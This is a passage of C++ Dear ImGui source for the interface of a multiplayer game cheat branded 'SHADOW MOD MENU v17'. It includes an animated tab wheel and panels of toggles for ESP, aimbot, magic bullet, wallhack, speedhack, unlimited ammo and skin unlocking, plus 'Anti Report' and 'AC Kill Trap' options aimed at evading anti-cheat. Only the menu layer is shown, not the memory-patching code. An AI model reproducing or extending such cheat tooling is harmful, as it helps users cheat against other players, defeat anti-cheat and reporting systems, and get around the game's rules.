        float winH = 446.0f;
        ImGui::SetNextWindowPos(ImVec2((io.DisplaySize.x - winW) * 0.5f + 26.0f, (io.DisplaySize.y - winH) * 0.5f), ImGuiCond_FirstUseEver);
        ImGui::SetNextWindowSize(ImVec2(winW, winH), ImGuiCond_FirstUseEver);
        ImGui::SetNextWindowSizeConstraints(ImVec2(580, 340), ImVec2(1080, 760));

        // === RADIAL SPINNING WHEEL NAV (behind window, matches shadow_v17_preview.html) ===
        {
            static int activeWheelIdx = 0;
            static float currentWheelAngle = 0.0f;
            static float targetWheelAngle = 0.0f;
            static float wheelVelocity = 0.0f;
            static bool isDraggingWheel = false;
            static bool isCoasting = false;
            static float dragTotalDist = 0.0f;
            static bool suppressNextClick = false;
            static float suppressTimer = 0.0f;
            static float rollP = 0.0f;
            static float rollTarget = showMenu ? 1.0f : 0.0f;
            // (unused)
            // shadowTabs is defined later; forward-declare via lambda capture of global? We'll define tabs here.
            // (shadowTabs defined below in original code; replicate minimal list here)
            struct WTab { const char* icon; const char* tooltip; int id; };
            static const WTab wTabs[] = {
                { ICON_EYE,        "Visuals",       0 },
                { ICON_CROSSHAIRS, "Aiming",        1 },
                { ICON_DATABASE,   "Server Memory", 2 },
                { ICON_SLIDERS,    "Server Config", 3 },
                { ICON_PALETTE,    "Skins",         4 },
                { ICON_STAR,       "Favorites",     5 },
                { ICON_GEAR,       "Settings",      6 },
                { ICON_BARS,       "Feed",          8 },
                { ICON_SAVE,       "Cloud Config",  9 },
            };
            const int WHEEL_COUNT = 9;
            const float WHEEL_RADIUS = 136.0f;
            const float WHEEL_CX = 160.0f;
            const float WHEEL_CY = 160.0f;
            const float STEP_ANGLE = (2.0f * 3.14159265f) / (float)WHEEL_COUNT;

            rollTarget = showMenu ? 1.0f : 0.0f;
            rollP += (rollTarget - rollP) * 0.1f;
            if (fabsf(rollTarget - rollP) < 0.002f) rollP = rollTarget;
            float rollE = rollP * rollP * (3.0f - 2.0f * rollP);

            ImVec2 wPos = ImVec2((io.DisplaySize.x - winW) * 0.5f + 26.0f, (io.DisplaySize.y - winH) * 0.5f);
            ImVec2 wheelCenter = ImVec2(wPos.x - 68.0f, wPos.y + winH * 0.5f);
            ImVec2 wheelContainerPos = ImVec2(wheelCenter.x - 160.0f, wheelCenter.y - 160.0f);

            // animation update
            if (isDraggingWheel) {
                int liveIdx = (int)roundf(-currentWheelAngle / STEP_ANGLE);
                int normIdx = ((liveIdx % WHEEL_COUNT) + WHEEL_COUNT) % WHEEL_COUNT;
                if (normIdx != activeWheelIdx) {
                    activeWheelIdx = normIdx;
                    tab = wTabs[normIdx].id;
                    tabAnim = 1.0f;
                    tabPhase = 0;
                    pendingTab = -1;
                }
            } else if (isCoasting) {
                currentWheelAngle += wheelVelocity;
                wheelVelocity *= 0.91f;
                int liveIdx = (int)roundf(-currentWheelAngle / STEP_ANGLE);
                int normIdx = ((liveIdx % WHEEL_COUNT) + WHEEL_COUNT) % WHEEL_COUNT;
                if (normIdx != activeWheelIdx) {
                    activeWheelIdx = normIdx;
                    tab = wTabs[normIdx].id;
                    tabAnim = 1.0f;
                    tabPhase = 0;
                    pendingTab = -1;
                }
                if (fabsf(wheelVelocity) < 0.004f) {
                    isCoasting = false;
                    int nearestStep = (int)roundf(-currentWheelAngle / STEP_ANGLE);
                    targetWheelAngle = -nearestStep * STEP_ANGLE;
                    int nidx = ((nearestStep % WHEEL_COUNT) + WHEEL_COUNT) % WHEEL_COUNT;
                    activeWheelIdx = nidx;
                    tab = wTabs[nidx].id;
                    tabAnim = 1.0f;
                    tabPhase = 0;
                    pendingTab = -1;
                }
            } else {
                currentWheelAngle += (targetWheelAngle - currentWheelAngle) * 0.16f;
                if (fabsf(targetWheelAngle - currentWheelAngle) < 0.0006f) currentWheelAngle = targetWheelAngle;
            }

            // drag input
            ImVec2 mouse = io.MousePos;
            bool inWheel = (mouse.x >= wheelContainerPos.x && mouse.x <= wheelContainerPos.x + 320.0f &&
                            mouse.y >= wheelContainerPos.y && mouse.y <= wheelContainerPos.y + 320.0f);
            if (isDraggingWheel) {
                if (!io.MouseDown[0]) {
                    isDraggingWheel = false;
                    if (dragTotalDist > 6.0f) {
                        suppressNextClick = true;
                        suppressTimer = 0.05f;
                        if (fabsf(wheelVelocity) > 0.015f) isCoasting = true;
                        else {
                            int nearestStep = (int)roundf(-currentWheelAngle / STEP_ANGLE);
                            targetWheelAngle = -nearestStep * STEP_ANGLE;
                            int nidx = ((nearestStep % WHEEL_COUNT) + WHEEL_COUNT) % WHEEL_COUNT;
                            activeWheelIdx = nidx;
                            tab = wTabs[nidx].id;
                            tabAnim = 0.0f;
                        }
                    }
                } else {
                    float dy = io.MouseDelta.y;
                    dragTotalDist += fabsf(dy);
                    float dAngle = -dy / WHEEL_RADIUS;
                    currentWheelAngle += dAngle;
                    float dt = io.DeltaTime > 0.0f ? io.DeltaTime : 0.016f;
                    wheelVelocity = (dAngle / dt) * 0.016f;
                }
            } else if (inWheel && io.MouseClicked[0]) {
                isDraggingWheel = true;
                isCoasting = false;
                wheelVelocity = 0.0f;
                dragTotalDist = 0.0f;
            }

            if (suppressNextClick) {
                suppressTimer -= io.DeltaTime;
                if (suppressTimer <= 0.0f) { suppressNextClick = false; suppressTimer = 0.0f; }
            }

            // draw wheel window
            if (rollP > 0.01f) {
                ImGui::SetNextWindowPos(wheelContainerPos);
                ImGui::SetNextWindowSize(ImVec2(320, 320));
                ImGui::PushStyleColor(ImGuiCol_WindowBg, ImVec4(0,0,0,0));
                ImGui::PushStyleVar(ImGuiStyleVar_WindowPadding, ImVec2(0,0));
                ImGui::PushStyleVar(ImGuiStyleVar_WindowRounding, 0.0f);
                ImGui::Begin("##WheelNav", nullptr, ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoResize | ImGuiWindowFlags_NoMove | ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoSavedSettings | ImGuiWindowFlags_NoBackground);
                {
                    ImDrawList* wDraw = ImGui::GetWindowDrawList();
                    float op = ImClamp(rollP * 1.6f, 0.0f, 1.0f);
                    // arc rings
                    wDraw->AddCircle(wheelCenter, 160.0f - 24.0f, IM_COL32(255,140,40, (int)(64*op)), 64, 1.0f);
                    wDraw->AddCircle(wheelCenter, 160.0f - 52.0f, IM_COL32(80, 220, 255, (int)(36*op)), 64, 1.0f);
                    // ticks (rotating) - simple
                    // focal glow
                    // focal marker
                    ImVec2 markerPos = ImVec2(wheelContainerPos.x + 2.0f, wheelCenter.y - 12.0f);
                    wDraw->AddRectFilled(markerPos, ImVec2(markerPos.x + 4.0f, markerPos.y + 24.0f), IM_COL32(255,140,40, (int)(255*op)), 2.0f);
                    // items
                    for (int i = 0; i < WHEEL_COUNT; i++) {
                        const float PI_VAL = 3.14159265f;
                        float baseAngle = PI_VAL + i * STEP_ANGLE + currentWheelAngle;
                        float angle = baseAngle - (1.0f - rollE) * PI_VAL * 2.25f;
                        float r = WHEEL_RADIUS * rollE;
                        float x = WHEEL_CX + cosf(angle) * r;
                        float y = WHEEL_CY + sinf(angle) * r;
                        ImVec2 itemPos = ImVec2(wheelContainerPos.x + x - 20.0f, wheelContainerPos.y + y - 20.0f);
                        bool isSel = (i == activeWheelIdx);
                        int bgA = (int)(235 * op * (isSel ? 1.0f : 0.2f));
                        ImU32 bg = isSel ? IM_COL32(255,140,40, (int)(235*op)) : IM_COL32(80, 40, 120, (int)(46*op));
                        wDraw->AddRectFilled(itemPos, ImVec2(itemPos.x + 40.0f, itemPos.y + 40.0f), bg, 8.0f);
                        if (isSel) wDraw->AddRect(itemPos, ImVec2(itemPos.x + 40.0f, itemPos.y + 40.0f), IM_COL32(80,220,255, (int)(255*op)), 8.0f, 0, 1.2f);
                        const char* icon = wTabs[i].icon;
                        ImVec2 iSz = ImGui::CalcTextSize(icon);
                        ImU32 iCol = isSel ? IM_COL32(255,250,240, (int)(255*op)) : IM_COL32(201,185,156, (int)(200*op));
                        wDraw->AddText(ImVec2(itemPos.x + (40.0f - iSz.x)*0.5f, itemPos.y + (40.0f - iSz.y)*0.5f), iCol, icon);
                        // invisible button for click
                        ImGui::SetCursorScreenPos(itemPos);
                        ImGui::PushID(i + 9000);
                        if (ImGui::InvisibleButton("##wheelitem", ImVec2(40.0f, 40.0f))) {
                            if (!suppressNextClick) {
                                activeWheelIdx = i;
                                // Two-phase transition: fade out current, then fade in new
                                if (wTabs[i].id != tab && tabPhase == 0) {
                                    pendingTab = wTabs[i].id;
                                    tabPhase = 1;
                                } else {
                                    tab = wTabs[i].id;
                                    tabAnim = 1.0f;
                                    tabPhase = 0;
                                    pendingTab = -1;
                                }
                                targetWheelAngle = currentWheelAngle + 0; // will snap via select logic
                                // compute target angle to bring item to focal
                                float desired = -(float)i * STEP_ANGLE;
                                targetWheelAngle = currentWheelAngle + (desired - (fmodf(currentWheelAngle, (2.0f*3.14159265f)) )); 
                                // simpler: set target to -i*step, adjusted
                                targetWheelAngle = - (float)i * STEP_ANGLE;
                                // adjust by nearest full turn
                                float diff = targetWheelAngle - currentWheelAngle;
                                // normalize to shortest
                                while (diff > 3.14159265f) diff -= 2.0f*3.14159265f;
                                while (diff < -3.14159265f) diff += 2.0f*3.14159265f;
                                targetWheelAngle = currentWheelAngle + diff;
                                isCoasting = false;
                                wheelVelocity = 0.0f;
                            }
                        }
                        if (ImGui::IsItemHovered()) ImGui::SetTooltip("%s", wTabs[i].tooltip);
                        ImGui::PopID();
                    }
                    // label chip
                    const char* label = wTabs[activeWheelIdx].tooltip;
                    ImVec2 lSz = ImGui::CalcTextSize(label);
                    ImVec2 chipPos = ImVec2(wheelContainerPos.x + 8.0f, wheelContainerPos.y - 26.0f);
                    wDraw->AddRectFilled(chipPos, ImVec2(chipPos.x + lSz.x + 20.0f, chipPos.y + 20.0f), IM_COL32(12, 8, 24, (int)(230*op)), 999.0f);
                    wDraw->AddRect(chipPos, ImVec2(chipPos.x + lSz.x + 20.0f, chipPos.y + 20.0f), IM_COL32(255, 140, 40, (int)(255*op)), 999.0f, 0, 1.0f);
                    wDraw->AddText(ImVec2(chipPos.x + 10.0f, chipPos.y + (20.0f - lSz.y)*0.5f), IM_COL32(80, 220, 255, (int)(255*op)), label);
                }
                ImGui::End();
                ImGui::PopStyleVar(2);
                ImGui::PopStyleColor();
            }
        }

        ImGui::PushStyleColor(ImGuiCol_WindowBg, ImVec4(0.04f, 0.02f, 0.10f, 0.96f * menuAnim));   // cosmic dark purple
        ImGui::PushStyleColor(ImGuiCol_Border, ImVec4(0.95f, 0.50f, 0.12f, 0.90f * menuAnim));   // portal orange
        ImGui::PushStyleColor(ImGuiCol_ChildBg, ImVec4(0.06f, 0.03f, 0.14f, 0.92f));             // cosmic
        ImGui::PushStyleColor(ImGuiCol_ScrollbarBg, IM_COL32(12, 8, 24, 120));
        ImGui::PushStyleColor(ImGuiCol_ScrollbarGrab, IM_COL32(200, 100, 30, 180));
        ImGui::PushStyleColor(ImGuiCol_ScrollbarGrabHovered, IM_COL32(255, 140, 40, 240));
        ImGui::PushStyleVar(ImGuiStyleVar_WindowRounding, 10.0f);
        ImGui::PushStyleVar(ImGuiStyleVar_WindowPadding, ImVec2(12, 10));
        ImGui::PushStyleVar(ImGuiStyleVar_Alpha, menuAnim);

        ImGui::Begin("##ShadowModMenuV17", nullptr, ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoScrollWithMouse);

        ImVec2 wPos = ImGui::GetWindowPos();
        ImVec2 wSize = ImGui::GetWindowSize();
        ImDrawList* winDraw = ImGui::GetWindowDrawList();
        winDraw->AddRect(wPos, ImVec2(wPos.x + wSize.x, wPos.y + wSize.y), IM_COL32(255, 140, 40, (int)(230 * menuAnim)), 10.0f, 0, 1.5f);

        // --- TOP HEADER BAR (No scrollbar, clean 3-zone layout like Picture 1) ---
        ImGui::BeginChild("ShadowTopHeader", ImVec2(0, 54), true, ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoScrollWithMouse);
        {
            ImVec2 hPos = ImGui::GetWindowPos();
            float hW = ImGui::GetWindowWidth();
            ImDrawList* hDraw = ImGui::GetWindowDrawList();

            // Left: SHADOW MOD MENU v17 + Session timer
            ImGui::SetCursorPos(ImVec2(12, 7));
            ImGui::TextColored(ImVec4(1.0f, 0.55f, 0.15f, 1.0f), "SHADOW");          // portal orange
            ImGui::SameLine(0, 6);
            ImGui::TextColored(ImVec4(0.85f, 0.90f, 1.0f, 0.95f), "MOD MENU v17");   // cosmic cyan-white

            ImGui::SetCursorPos(ImVec2(12, 26));
            ImGui::TextColored(ImVec4(0.62f, 0.56f, 0.44f, 0.95f), "Session %02dh %02dm %02ds", onlineHours, onlineMinutes, onlineSeconds);

            // Center: Gold-bordered pill with Online + FPS
            int hdrOnline = 0;
            { std::lock_guard<std::mutex> lock(globalStatusMutex); hdrOnline = onlineNow; }
            char hdrStats[64];
            snprintf(hdrStats, sizeof(hdrStats), "%s %d   %s %d FPS", ICON_USERS, hdrOnline, ICON_BOLT, (int)io.Framerate);
            ImVec2 stSz = ImGui::CalcTextSize(hdrStats);
            float pillW = stSz.x + 28.0f;
            float pillH = 28.0f;
            ImVec2 pillMin(hPos.x + (hW - pillW) * 0.5f, hPos.y + (54.0f - pillH) * 0.5f);
            ImVec2 pillMax(pillMin.x + pillW, pillMin.y + pillH);
            hDraw->AddRectFilled(pillMin, pillMax, IM_COL32(12, 8, 24, 235), 6.0f);
            hDraw->AddRect(pillMin, pillMax, IM_COL32(255, 140, 40, 200), 6.0f, 0, 1.0f);
            hDraw->AddText(ImVec2(pillMin.x + 14.0f, pillMin.y + (pillH - stSz.y) * 0.5f), IM_COL32(200, 230, 255, 255), hdrStats);

            // Right: EN + Minimize button
            ImGui::SetCursorPos(ImVec2(hW - 82.0f, 11.0f));
            ZetaButton("##ShadowLangBtn", "EN", ImVec2(34, 28), IM_COL32(240, 205, 130, 255));
            ImGui::SameLine(0, 6);
            if (ZetaButton("##ShadowMinBtn", ICON_VIDEO, ImVec2(30, 28), IM_COL32(240, 185, 65, 255))) {
                showMenu = false;
            }
        }
        ImGui::EndChild();
        ImGui::Spacing();

        ImGui::PushStyleVar(ImGuiStyleVar_Alpha, menuAnim * tabAnim);
        ImGui::BeginChild("FlyoutContentBlock", ImVec2(0, 0), false);

        if (tab == 0) {
            ImGui::Columns(2,"EspGrid", false);
            ImGui::SetColumnWidth(0, ImGui::GetWindowWidth() * 0.48f);

            ImGui::BeginChild("EspLeftCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor, ICON_EYE" VISUALS");
            ImGui::Separator(); ImGui::Spacing();

            OxChip(ICON_EYE" Esp Enable", &sBool["Esp Enable"]);
            OxChip(ICON_ARROW_UP_Z_A" Esp Line", &sBool["Esp Line"]);
            if (sBool["Esp Line"])
                OxSelector(ICON_SITEMAP" Style", &sInt["#line"], {"Top","Bot","Center"});

            OxChip(ICON_SQUARE_FULL" Esp Box", &sBool["Esp Box"]);
            if (sBool["Esp Box"])
                OxSelector(ICON_CROP_SIMPLE" Style", &sInt["#Box"], {"Corner Box","Full Box","Target Lock"});

            ImGui::EndChild();
            ImGui::NextColumn();

            ImGui::BeginChild("EspRightCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor, ICON_ADDRESS_CARD" NAMES");
            ImGui::Separator(); ImGui::Spacing();

            OxChip(ICON_ADDRESS_CARD" Esp Name + Health", &sBool["Esp Name"]);
            if (sBool["Esp Name"])
                OxSelector(ICON_HEART_PULSE" Style", &sInt["#hp"], {"Top","Left Side","Right Side"});

            OxChip(ICON_RULER_COMBINED" Esp Distance", &sBool["Esp Distance"]);
            OxChip(ICON_USERS_BETWEEN_LINES" Esp Count", &sBool["Esp Count"]);
            OxChip(ICON_EYE" Visible Checker", &sBool["VISCHECK"]);

            if (!LiteOn() || LiteHas("EspSkeleton")) OxChip(ICON_BONE" Esp Skeleton", &sBool["Esp Skeleton"]);
            if (!LiteOn() || LiteHas("EspHealth")) OxChip(ICON_HEART" Esp Health", &sBool["Esp Health"]);
            if (!LiteOn() || LiteHas("Spectate")) OxChip(ICON_EYE" Spectate Warning", &sBool["Spectate Warning"]);
            if (!LiteOn() || LiteHas("Crosshair")) OxChip(ICON_CROSSHAIRS" Custom Crosshair", &sBool["Custom Crosshair"]);

            ImGui::EndChild();
            ImGui::Columns(1);
        }
        else if (tab == 1) {
            ImGui::Columns(2,"AimGrid", false);
            ImGui::SetColumnWidth(0, ImGui::GetWindowWidth() * 0.48f);

            ImGui::BeginChild("AimLeftCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor, ICON_CROSSHAIRS" AIMING");
            ImGui::Separator(); ImGui::Spacing();

            OxChip(ICON_CROSSHAIRS" Enable Bullet Track", &sBool["Bullet"]);
            OxChip(ICON_USER_SHIELD" Enable Aimbot", &sBool["Aimbot"]);
            if (sBool["Aimbot"]) {
                OxSeekbar(ICON_STAIRS" Speed Aim", &sFloat["smootaim"], 0.000f, 0.3f);
            }
            OxChip(ICON_EYE_SLASH" Hide Fov", &sBool["hdfov"]);

            if (!LiteOn() || LiteHas("HdfovAim")) OxChip(ICON_EYE_SLASH" Hide FOV Aim", &sBool["hdfovAim"]);
            if (!LiteOn() || LiteHas("SpreadTarget")) OxChip(ICON_BULLSEYE" Multi Target", &sBool["SpreadTarget"]);
            if (!LiteOn() || LiteHas("TeleportBullet")) OxChip(ICON_BOLT" Wallshot", &sBool["TeleportBullet"]);
            OxChip(ICON_EYE" Visible Checker", &sBool["VISCHECKAIMING"]);
            ImGui::EndChild();
            ImGui::NextColumn();

            ImGui::BeginChild("AimRightCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor, ICON_BULLSEYE" CONFIG");
            ImGui::Separator(); ImGui::Spacing();

            OxSelector(ICON_BULLSEYE" Target:", &sInt["#TARG"], {"HEADS","CHESTS","BODY"});
            OxSelector(ICON_SATELLITE_DISH" Nearby:", &sInt["#DIST"], {"DISTANCE","CIRCLE FOV"});
            if (sInt["#DIST"] == 1) {
                OxSeekbar(ICON_EXPAND" Fov Size", &sInt["fov"], 0.0f, 500.f);
            }
            OxSelector(ICON_HAND_POINTER" Trigger:", &sInt["#TRIG"], {"NONE","SHOOTING","SCOPING"});

            ImGui::EndChild();
            ImGui::Columns(1);
        }
        else if (tab == 2) {
            ImGui::BeginChild("ServerMemoryCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor, ICON_DATABASE" SERVER MEMORY");
            ImGui::Separator(); ImGui::Spacing();
            ImGui::Columns(2, "ServerMemoryGrid", false);
            OxChip(ICON_GHOST" Wallhack", &sBool["Wallhack"]);
            OxChip(ICON_HEARTBEAT" Red Wallhack", &sBool["Red Wallhack"]);
            OxChip(ICON_SATELLITE" Advance Uav", &sBool["Advance Uav"]);
            OxChip(ICON_COMPASS" No Recoil", &sBool["No Recoil"]);
            OxChip(ICON_CLOVER" No Reload", &sBool["No Reload"]);
            OxChip(ICON_WAVE_SQUARE" No Spread", &sBool["No Spread"]);
            OxChip(ICON_HAND_FIST" No Shake", &sBool["No Shake"]);
            OxChip(ICON_BURST" Shot Cost Gun", &sBool["Shot Cost Gun"]);
            OxChip(ICON_BURST" Unli Ammo", &sBool["Unli Ammo"]);
            OxChip(ICON_CLOVER" No Consume", &sBool["No Consume"]);
            OxChip(ICON_EYE" Fast Scope", &sBool["Fast Scope"]);
            OxChip(ICON_GUN" Fast Shot Sniper", &sBool["Fast Shot Sniper"]);
            OxChip(ICON_REPEAT" Fast Switch", &sBool["Fast Switch"]);
            OxChip(ICON_FIRE_FLAME_CURVED" Auto Fire 0 Cd", &sBool["Auto Fire 0 Cd"]);
            ImGui::NextColumn();
            OxChip(ICON_BOLT_LIGHTNING" No Sprint-Fire Delay", &sBool["No Sprint-Fire Delay"]);
            OxChip(ICON_TEMPERATURE_LOW" No OverHeat", &sBool["No OverHeat"]);
            OxChip(ICON_ARROW_UP_RIGHT_FROM_SQUARE" Weapon Range++", &sBool["Weapon Range++"]);
            OxChip(ICON_GAUGE_HIGH" Speedhack x2", &sBool["Speedhack x2"]);
            OxChip(ICON_PERSON_SWIMMING" Fast Swim", &sBool["Fast Swim"]);
            OxChip(ICON_XMARK" Auto Parachute", &sBool["Auto Parachute"]);
            OxChip(ICON_USER_SHIELD" Weapon Kinetic Armor", &sBool["Weapon Kinetic Armor"]);
            OxChip(ICON_CROSSHAIRS" FHJ", &sBool["FHJ"]);
            OxChip(ICON_WATER" Under Water", &sBool["Under Water"]);
            OxChip(ICON_BLUESKY" BlackSky", &sBool["BLACKSKY"]);
            OxChip(ICON_EYE_SLASH" No Crosshair", &sBool["No Crosshair"]);
            OxChip(ICON_GAUGE_HIGH" Jet + Boost Slide", &sBool["Jet + Boost Slide"]);
            OxChip(ICON_ARROW_UP_RIGHT_FROM_SQUARE" Jet + Jump Time", &sBool["Jet + Jump Time"]);
            OxChip(ICON_USER" Esp Name v1", &sBool["Esp Name v1"]);
            OxChip(ICON_USER_TAG" Esp Name v2", &sBool["Esp Name v2"]);
            ImGui::Columns(1);
            ImGui::EndChild();
        }
        else if (tab == 3) {
            ImGui::BeginChild("FineTuningCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor,"Character/Aim");
            ImGui::Separator(); ImGui::Spacing();

            OxChip(ICON_CROSSHAIRS" Normal Hitbox", &sBool["Normal Hitbox"]);
            if (sBool["Normal Hitbox"]) {
                OxSeekbar(ICON_CHART_LINE" Increase++", &sFloat["Increase++"], 0.0f, 1.0f);
            }

            OxChip(ICON_WAND_MAGIC_SPARKLES" Magic Bullet", &sBool["MBM"]);
            if (sBool["MBM"]) {
                OxSelector(ICON_WAND_MAGIC_SPARKLES" Magic Bullet", &sInt["Modify Hitbox"], {"Off","Head","Upbody","Body"});
                if (sInt["Modify Hitbox"] != 0) {
                    OxSeekbar(ICON_CHART_LINE" Increase++", &sFloat["Increase++"], 0.0f, 1.5f);
                }
            }

            OxChip(ICON_WAND_MAGIC_SPARKLES" AIMBOT", &sBool["SMBOOT"]);
            if (sBool["SMBOOT"]) {
                OxSeekbar(ICON_ARROWS_UP_DOWN_LEFT_RIGHT" Strength", &sInt["Aim Assist"], 0, 100);
                OxSeekbar(ICON_ARROWS_UP_DOWN_LEFT_RIGHT" Aimbot Fov XY", &sFloat["Aim Assist AdjusterX"], 0.0f, 100.f);
            }

            ImGui::Spacing(); ImGui::Separator(); ImGui::Spacing();
            OxSeekbar(ICON_RUNNING" Sprint Boost", &sInt["Sprint Boost"], 0.0f, 20.0f);
            OxSeekbar(ICON_SNOWBOARDING" Snow Board", &sInt["Snow Speed"], 0.0f, 100.0f);
            OxSeekbar(ICON_SKATING" Slide", &sInt["Long Slide"], 0.0f, 100.0f);
            OxSeekbar(ICON_PERSON_FALLING" Dive", &sInt["Fast Dive"], 0.0f, 100.0f);

            ImGui::Spacing(); ImGui::Separator(); ImGui::Spacing();
            ImGui::TextColored(rebColor,"Shadow Port");
            if (!LiteOn() || LiteHas("SilentSteps")) OxChip(ICON_GHOST" Silent Steps", &sBool["Silent Steps"]);
            if (!LiteOn() || LiteHas("FogRemover")) OxChip(ICON_CLOUD" Fog Remover", &sBool["Fog Remover"]);
            if (!LiteOn() || LiteHas("ColdBlooded")) OxChip(ICON_SNOWFLAKE" Cold-Blooded", &sBool["Cold-Blooded"]);
            if (!LiteOn() || LiteHas("AlwaysSprint")) OxChip(ICON_RUNNING" Always Sprint", &sBool["Always Sprint"]);
            if (!LiteOn() || LiteHas("HighJump")) OxChip(ICON_ARROW_UP" High Jump", &sBool["High Jump"]);
            if ((!LiteOn() || LiteHas("HighJump")) && sBool["High Jump"])
                OxSeekbar(ICON_CHART_LINE" Jump Power", &sFloat["Jump Power"], 1.0f, 3.0f);
            if (!LiteOn() || LiteHas("RapidFire")) OxChip(ICON_BOLT" Rapid Fire", &sBool["Rapid Fire"]);
            if (!LiteOn() || LiteHas("NoFlinch")) OxChip(ICON_SHIELD_HALVED" No Flinch", &sBool["No Flinch"]);
            if (!LiteOn() || LiteHas("NoCostAmmo")) OxChip(ICON_COINS" No-Cost Ammo", &sBool["No-Cost Ammo"]);
            if (!LiteOn() || LiteHas("FovSlider")) OxChip(ICON_EXPAND" FOV Slider", &sBool["FOV Slider"]);
            if ((!LiteOn() || LiteHas("FovSlider")) && sBool["FOV Slider"])
                OxSeekbar(ICON_CHART_LINE" FOV Value", &sFloat["FOV Value"], 50.0f, 120.0f);
            if (!LiteOn() || LiteHas("NoFall")) OxChip(ICON_FEATHER" No Fall Damage", &sBool["No Fall Damage"]);
            if (!LiteOn() || LiteHas("PickupRange")) OxChip(ICON_BOX_OPEN" Pickup Range", &sBool["brpickuprange2"]);
            if ((!LiteOn() || LiteHas("PickupRange")) && sBool["brpickuprange2"])
                OxSeekbar(ICON_CHART_LINE" Pickup Range", &sFloat["brpickuprange"], 1.0f, 500.0f);
            if (!LiteOn() || LiteHas("SpeedSlider")) OxChip(ICON_GAUGE_HIGH" Speed Hack", &sBool["spdhack"]);
            if ((!LiteOn() || LiteHas("SpeedSlider")) && sBool["spdhack"])
                OxSeekbar(ICON_CHART_LINE" Speed", &sInt["spdhack"], 1.0f, 10.0f);
            if (!LiteOn() || LiteHas("Snowboard")) OxChip(ICON_SNOWBOARDING" Snowboard", &sBool["snowboard"]);
            if (!LiteOn() || LiteHas("LongSlide")) OxChip(ICON_ARROW_RIGHT" Long Slide", &sBool["longslide"]);
            if ((!LiteOn() || LiteHas("LongSlide")) && sBool["longslide"])
                OxSeekbar(ICON_CHART_LINE" Slide Speed", &sInt["Long Slide"], 0.0f, 100.0f);
            if (!LiteOn() || LiteHas("FastDive")) OxChip(ICON_PLANE_UP" Fast Dive", &sBool["fastdive"]);
            if ((!LiteOn() || LiteHas("FastDive")) && sBool["fastdive"])
                OxSeekbar(ICON_CHART_LINE" Dive Speed", &sInt["Fast Dive"], 0.0f, 100.0f);
            OxChip(ICON_GAUGE_HIGH" Unlock Max FPS", &sBool["Unlock Max FPS"]);
            OxChip(ICON_SHIELD" Anti Report", &sBool["Anti Report"]);
            OxChip(ICON_SKULL" AC Kill Trap", &sBool["AC Kill Trap"]);
            OxChip(ICON_SHIELD" AC Trap Block", &sBool["AC Trap Block"]);
            ImGui::EndChild();
        }
        else if (tab == 4) {
            float totalWidth = ImGui::GetContentRegionAvail().x;
            ImGui::PushStyleVar(ImGuiStyleVar_ItemSpacing, ImVec2(6.0f, 6.0f));
            ImGui::PushStyleVar(ImGuiStyleVar_FramePadding, ImVec2(6.0f, 6.0f));

            ImGui::Columns(2, "ZetaSkinMenu_TwoColumnLayout", false);
            ImGui::SetColumnWidth(0, totalWidth * 0.30f);
            ImGui::SetColumnWidth(1, totalWidth * 0.70f);

            ImGui::PushStyleVar(ImGuiStyleVar_ChildRounding, 4.0f);
            ImGui::BeginChild("ZetaLeftControls", ImVec2(0, 0), true);
            ImGui::Dummy(ImVec2(0.0f, 4.0f));
            float leftWidth = ImGui::GetContentRegionAvail().x;

            ImGui::TextDisabled("Type:");
            static const std::vector<std::string> cats = { ICON_GUN" Weapons", ICON_USER" Heroes" };

            if (ZetaCombo("##CategoryCombo", &currentSkinType, cats, 32.0f)) {
                currentRarityIndex = 0;
                searchQuery[0] = '\0';
                searchQuery2[0] = '\0';
            }

            ImGui::Dummy(ImVec2(0.0f, 2.0f));
            ImGui::TextDisabled("Rarity:");
            static const std::vector<std::string> rarityItems = { ICON_ALIGN_LEFT" All", ICON_MYTHIC" Mythic", ICON_LEGENDARY" Legendary", ICON_EPIC" Epic" };

            if (ZetaCombo("##RarityCombo", &currentRarityIndex, rarityItems, 32.0f)) {
                char* targetBuf = (currentSkinType == 1) ? searchQuery2 : searchQuery;
                if (targetBuf != nullptr) {
                    targetBuf[0] = '\0';
                    if (currentRarityIndex == 1) strncat(targetBuf, ICON_MYTHIC, 3);
                    else if (currentRarityIndex == 2) strncat(targetBuf, ICON_LEGENDARY, 3);
                    else if (currentRarityIndex == 3) strncat(targetBuf, ICON_EPIC, 3);
                }
            }

            ImGui::Dummy(ImVec2(0.0f, 4.0f));
            ImGui::Separator();
            ImGui::Dummy(ImVec2(0.0f, 4.0f));
            ImGui::TextDisabled("Actions:");
            ImGui::Dummy(ImVec2(0.0f, 2.0f));

            float actionBtnWidth = (leftWidth - 6.0f) / 2.0f;
            const char* loadIcon = sBool["LoadAllSkin"] ? ICON_XMARK : ICON_DOWNLOAD;
            ImU32 loadIconColor = sBool["LoadAllSkin"] ? IM_COL32(255, 75, 75, 255) : IM_COL32(0, 210, 255, 255);
            extern std::atomic<bool> g_BatchScanActive;
            extern std::atomic<float> g_BatchScanProgress;
            extern std::atomic<long long> g_LastScanMs;
            bool scanRunning = g_BatchScanActive.load();
            float scanPct = g_BatchScanProgress.load();

            if (!scanRunning && ZetaButton("##ScanLoadSkinBtn", loadIcon, ImVec2(actionBtnWidth, 32.0f), loadIconColor)) {
                if (!sBool["LoadAllSkin"]) {
                    sBool["InitializeSkin"] = true;
                    sBool["LoadAllSkin"] = true;
                } else {
                    sBool["LoadAllSkin"] = false;
                }
            }
            if (ImGui::IsItemHovered()) {
                ImGui::SetTooltip("%s", sBool["LoadAllSkin"] ? "Unload All Skins" : "Scan + Load All Skins");
            }

            ImGui::SameLine(0, 6.0f);
            if (sBool["LoadAllSkin"]) {
                ImU32 kbColor = sBool["keyboard"] ? IM_COL32(0, 255, 150, 255) : IM_COL32(200, 205, 215, 255);
                if (ZetaButton("##ToggleKBBtn", ICON_KEYBOARD, ImVec2(actionBtnWidth, 32.0f), kbColor)) {
                    sBool["keyboard"] = !sBool["keyboard"];
                }
                if (ImGui::IsItemHovered()) {
